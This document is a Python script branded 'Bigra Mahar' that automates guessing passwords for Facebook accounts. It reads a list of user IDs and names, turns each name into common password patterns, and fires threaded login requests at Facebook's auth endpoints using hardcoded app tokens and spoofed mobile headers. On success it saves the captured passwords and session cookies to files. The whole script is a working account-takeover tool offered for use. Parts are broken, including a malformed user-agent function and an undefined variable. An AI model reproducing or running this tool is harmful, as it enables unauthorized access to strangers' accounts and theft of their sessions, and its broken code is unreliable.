#---------------------[ IMPORT ]---------------------#
import requests,random,uuid,string,hashlib,json,os,base64,zlib,pip,urllib,urllib3,platform,math,smtplib,os,requests,json,time,re,random,sys,uuid,string,subprocess
try:
	os.system('clear') 
	from string import *
	from os import path
	from urllib.request import urlopen 
	from concurrent.futures import ThreadPoolExecutor as tred
	from bs4 import BeautifulSoup as sop
	from bs4 import BeautifulSoup
except ModuleNotFoundError:
	os.system('pip install requests futures==2 > /dev/null')
except:pass
#---------------------[ LOOP ]---------------------#
loop=0;oks=[];cps=[];twf=[];pcp=[];id=[];tokenku=[];plist = [];user=[];methods=[]
#---------------------[ COLOUR ]---------------------#
G="\033[1;32m";W="\x1b[1;97m";R="\x1b[38;5;160m";B="\033[1;90m";Y="\033[1;33m";T="\033[1;34m";E="\x1b[38;5;205m";O="\x1b[38;5;81m"
#---------------------[ STYLE ]---------------------#
xd=f" {R}[{W}={R}]{G}";xd1=f" {R}[{W}1{R}]{G}";xd2=f" {R}[{W}2{R}]{G}";xd0=f" {R}[{W}0{R}]{G}";xdx=f" {R}[{W}?{R}]{G}"
#---------------------[ CLEAR ]---------------------#
def clear():os.system('clear');print(logo)
def linex():print(f"{R}{47*'-'}")
#---------------------[ LOGO ]---------------------#
logo = f"""
d8888b. d888888b  d888b  d8888b.  .d8b.  
88  `8D   `88'   88' Y8b 88  `8D d8' `8b 
88oooY'    88    88      88oobY' 88ooo88 
88~~~b.    88    88  ooo 88`8b   88~~~88 
88   8D   .88.   88. ~8~ 88 `88. 88   88 
Y8888P' Y888888P  Y888P  88   YD YP   YP 
\033[1;37m------------------------------------------------\033[1;33m
\033[1;33m Owner       : \033[1;92m Bigra Mahar 
\033[1;33m Version     : \033[1;92m 14.0.1
\033[1;33m Tool Type   : \033[1;92m FREE
\033[1;37m------------------------------------------------\033[1;33m"""
#---------------------[ MAIN MENU ]---------------------#
def mahar():
	clear();print(f'{xd1} START {R}[{W}FILE{R}]{G} CLONING ');print(f'{xd0} EXIT TOOLS BROH ');linex();_m_a_h_a_r_=input(f'{xdx} SELECTION {R}:{W} ')
	if _m_a_h_a_r_ in ["1"]:____filemenu____()
	elif _m_a_h_a_r_ in ["0"]:exit()
	else:linex();print(f'{xd} OPTION NOT FOUND ');linex();time.sleep(1);print(f"{xd} TRY AGAIN ");time.sleep(1);mahar()
#---------------------[ FILE MENU ]---------------------#
def ____filemenu____():
	clear();print(f"{xd} EXAMPLE {R}:{G} /sdcard/filename.txt ");linex();file = input(f"{xdx} ENTER FILE NAME {R}:{W} ")
	try:
		fo = open(file,'r').read().splitlines()
	except FileNotFoundError:
		linex();print(f'{xd} FILE LOCATION NOT FOUND ');linex();time.sleep(1);print(f"{xd} TRY AGAIN BROTHER");time.sleep(1);____filemenu____()
	clear();print(f'{xd1} AUTO PASSWORD CLONING ');print(f'{xd2} MANUAL PASSWORD CLONING');linex();ppp = input(f'{xdx} SELECTION {R}:{W} ')
	if ppp in ['1','01']:plist.append('firstslast');plist.append('first last');plist.append('first123');plist.append('first1234');plist.append('first12345');plist.append('first@123');plist.append('first@@##');plist.append('first1122');plist.append('last123');plist.append('Firstlast');plist.append('First last')
	else:
		try:
			clear();print(f"{xd} EXAMPLE {R}:{G} BANGLADESH 5-30 {R}|{G} OTHERS 5-10");linex()
			ps_limit = int(input(f'{xdx} PASSWORDS LIMIT {R}:{W} '))
		except:
			ps_limit = 5
		clear();print(f"{xd} EXAMPLE {R}:{G} firstlast {R}|{G} first12 {R}|{G} first123 ");linex()
		for i in range(ps_limit):
			plist.append(input(f'{xd} PASSWORD NO{i+1} {R}:{W} '))
	clear();print(f"{xd1} METHOD M1 {R}[{W}API{R}] ");print(f"{xd2} METHOD M2 {R}[{W}GRAPH{R}] ");linex();method_choice = input(f"{xdx} SELECT METHOD {R}:{W} ")
	if method_choice in ['1', '01']:methods.append('M1')
	elif method_choice in ['2', '02']:methods.append('M2')
	with tred(max_workers=30) as ___mahar___:
		clear();total_ids = str(len(fo))
		print(f'{xd} TOTAL FILE UID {R}:{W} {total_ids} ');print(f"{xd} IF NO RESULT ON{R}|{G}OFF AIRPLANE MODE");print(f'{xd} YOUR CLONING STARTED{W}.{G}.{W}.{G}.{W}.{G}.{W}.{G}.{W}.{G}.');linex()
		for user in fo:
			ids,names = user.split('|')
			passlist = plist
			if "M1" in methods:___mahar___.submit(___methodM1___,ids,names,passlist)
			elif "M2" in methods:___mahar___.submit(___methodM2___,ids,names,passlist)
	print('\033[1;37m');linex();print(f'{xd} THE PROCESS HAS COMPLETED');print(f'{xd} TOTAL OK{R}|{G}CP {R}:{W} '+str(len(oks))+f'{R}|{W}'+str(len(cps)));linex();exit()
#---------------------[ USER AGENT ]---------------------#
def ____useragent____():
	____sexua____ = [
[FBAN/Orca-Android;FBAV/432.0.0.32.95;FBPN/com.facebook.orca;FBLC/en_US;FBBV/641480447;FBCR/Etisalat;FBMF/poco;FBBD/poco;FBDV/2201117PG;FBSV/11;FBCA/x86:armeabi-v7a;FBDM/{density=2.75,width=1440,height=2900};FB_FW/1;]	return ____ua____
#---------------------[ FILE METHOD M1 ]---------------------#
def ___methodM1___(ids,names,passlist):
        try:
                global loop,oks,cps
                sys.stdout.write(f'\r{xd}{W}-{R}[{G}MAHAR-M1{R}]{W}-{R}[{W}%s{R}]{W}-{R}[{G}%s{R}]{W}-{R}[{Y}%s{R}] '%(loop,len(oks),len(cps)));sys.stdout.flush()
                fn = names.split(' ')[0]
                try:
                        ln = names.split(' ')[1]
                except:
                        ln = fn
                for pw in passlist:
                        pas = pw.replace('first',fn.lower()).replace('First',fn).replace('last',ln.lower()).replace('Last',ln).replace('Name',names).replace('name',names.lower())
                        accessToken = '350685531728|62f8ce9f74b12f84c123cc23437a4a32'
                        random_seed = random.Random()
                        data = {
                            "adid": str(uuid.uuid4()),"format": "json","device_id": str(uuid.uuid4()),
                            "cpl": "true","family_device_id": str(uuid.uuid4()),"credentials_type": "device_based_login_password",
                            "error_detail_type": "button_with_disabled","source": "device_based_login",
                            "email": ids,"password": pas,"access_token": "350685531728%7C62f8ce9f74b12f84c123cc23437a4a32",
                            "generate_session_cookies": "1","meta_inf_fbmeta": "","advertiser_id": str(uuid.uuid4()),
                            "currently_logged_in_userid": "0","locale": "en_US","client_country_code": "US",
                            "method": "auth.login","fb_api_req_friendly_name": "authenticate",
                            "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler",
                            "api_key": "882a8490361da98702bf97a021ddc14d"}
                        headers = {
                            'User-Agent': ____useragent____(),'Content-Type': 'application/x-www-form-urlencoded',
                            'Host': 'graph.facebook.com','X-FB-Net-HNI': str(random.randint(20000, 40000)),
                            'X-FB-SIM-HNI': str(random.randint(20000, 40000)),'X-FB-Connection-Type': 'MOBILE.LTE',
                            'X-Tigon-Is-Retry': 'False','x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;nc=1;fc=0;bc=0;cid=d29d67d37eca387482a8a5b740f84f62',
                            'x-fb-device-group': '5120','X-FB-Friendly-Name': 'ViewerReactionsMutation',
                            'X-FB-Request-Analytics-Tags': 'graphservice','X-FB-HTTP-Engine': 'Liger',
                            'X-FB-Client-IP': 'True','X-FB-Server-Cluster': 'True',
                            'x-fb-connection-token': 'd29d67d37eca387482a8a5b740f84f62',}
                        url = 'https://api.facebook.com/auth/login'
                        po = requests.post(url,data=data,headers=headers).json()
                        if 'session_key' in po:
                                        cookies = ";".join(i["name"]+"="+i["value"] for i in po["session_cookies"])
                                        print(f'\r{xd}{W}-{R}[{G}MAHAR-OK{R}]{G} '+ids+' | '+pas+'\033[1;97m')
                                        print(f'\r{xd}{W}-{R}[{G}🍪{R}]{W} '+cookies);linex()
                                        open('/sdcard/MAHAR-FILE-M1-OK.txt','a').write(ids+'|'+pas+'|'+cookies+'\n')
                                        oks.append(ids)
                                        break
                        elif 'www.facebook.com' in po['error']['message']:
                                        print(f'\r{xd}{W}-{R}[{Y}MAHAR-CP{R}]{Y} '+ids+' | '+pas+'\033[1;97m')
                                        open('/sdcard/MAHAR-FILE-M1-CP.txt','a').write(ids+'|'+pas+'\n')
                                        cps.append(ids)
                                        break
                        else:continue
                loop+=1
        except Exception as e:
                pass
#---------------------[ FILE METHOD M2 ]---------------------#
def ___methodM2___(ids,names,passlist):
        try:
                global loop,oks,cps
                sys.stdout.write(f'\r{xd}{W}-{R}[{G}MAHAR-M2{R}]{W}-{R}[{W}%s{R}]{W}-{R}[{G}%s{R}]{W}-{R}[{Y}%s{R}] '%(loop,len(oks),len(cps)));sys.stdout.flush()
                fn = names.split(' ')[0]
                try:
                        ln = names.split(' ')[1]
                except:
                        ln = fn
                for pw in passlist:
                        pas = pw.replace('first',fn.lower()).replace('First',fn).replace('last',ln.lower()).replace('Last',ln).replace('Name',names).replace('name',names.lower())
                        accessToken = '350685531728|62f8ce9f74b12f84c123cc23437a4a32'
                        random_seed = random.Random()
                        adid = str(''.join(random_seed.choices(string.hexdigits, k=16)))
                        _____useragentxx_____ = f'[FBAN/FB4A;FBAV/'+str(random.randint(11,99))+'.0.0.'+str(random.randint(1111,9999))+';FBBV/'+str(random.randint(1111111,9999999))+';[FBAN/FB4A;FBAV/485.0.0.0.51;FBBV/456005032;FBDM/{density=2.25,width=720,height=1280};FBLC/it_IT;FBRV/256855919;FBCR/WINDTRE;FBMF/samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/CPH2071;FBSV/7.1.1;FBOP/19;FBCA/armeabi-v7a:armeabi;]'
                        data = {"adid": adid,
                        "format": "json",
                        "device_id": str(uuid.uuid4()),
                        "email": ids,"password": pas,
                        "generate_analytics_claims": "1",
                        "credentials_type": "password",
                        "source": "login",
                        "error_detail_type": "button_with_disabled",
                        "enroll_misauth": "false",
                        "generate_session_cookies": "1",
                        "generate_machine_id": "1",
                        "fb_api_req_friendly_name": "authenticate",}
                        headers={"Accept-Encoding": "gzip, deflate",
                        "Accept": "*/*",
                        "Connection": "keep-alive",
                        "User-Agent": ____useragent____(),
                        "Authorization": "OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32",
                        "X-FB-Friendly-Name": "authenticate",
                        "X-FB-Connection-Type": "unknown",
                        "Content-Type": "application/x-www-form-urlencoded",
                        "X-FB-HTTP-Engine": "Liger",
                        "Content-Length": "329",}
                        url = 'https://b-graph.facebook.com/auth/login'
                        po = requests.post(url,data=data,headers=headers).json()
                        if 'session_key' in po:
                                        cookies = ";".join(i["name"]+"="+i["value"] for i in po["session_cookies"])
                                        print(f'\r{xd}{W}-{R}[{G}MAHAR-OK{R}]{G} '+ids+' | '+pas+'\033[1;97m')
                                        print(f'\r{xd}{W}-{R}[{G}🍪{R}]{W} '+cookies);linex()
                                        open('/sdcard/MAHAR-FILE-M2-OK.txt','a').write(ids+'|'+pas+'|'+coki+'\n')
                                        oks.append(ids)
                                        break
                        elif 'www.facebook.com' in po['error']['message']:
                                        print(f'\r{xd}{W}-{R}[{Y}MAHAR-CP{R}]{Y} '+ids+' | '+pas+'\033[1;97m')
                                        open('/sdcard/MAHAR-FILE-M2-CP.txt','a').write(ids+'|'+pas+'\n')
                                        cps.append(ids)
                                        break
                        else:continue
                loop+=1
        except Exception as e:
                pass
#---------------------[ END CODE ]---------------------#
if __name__ == "__main__":
	mahar()


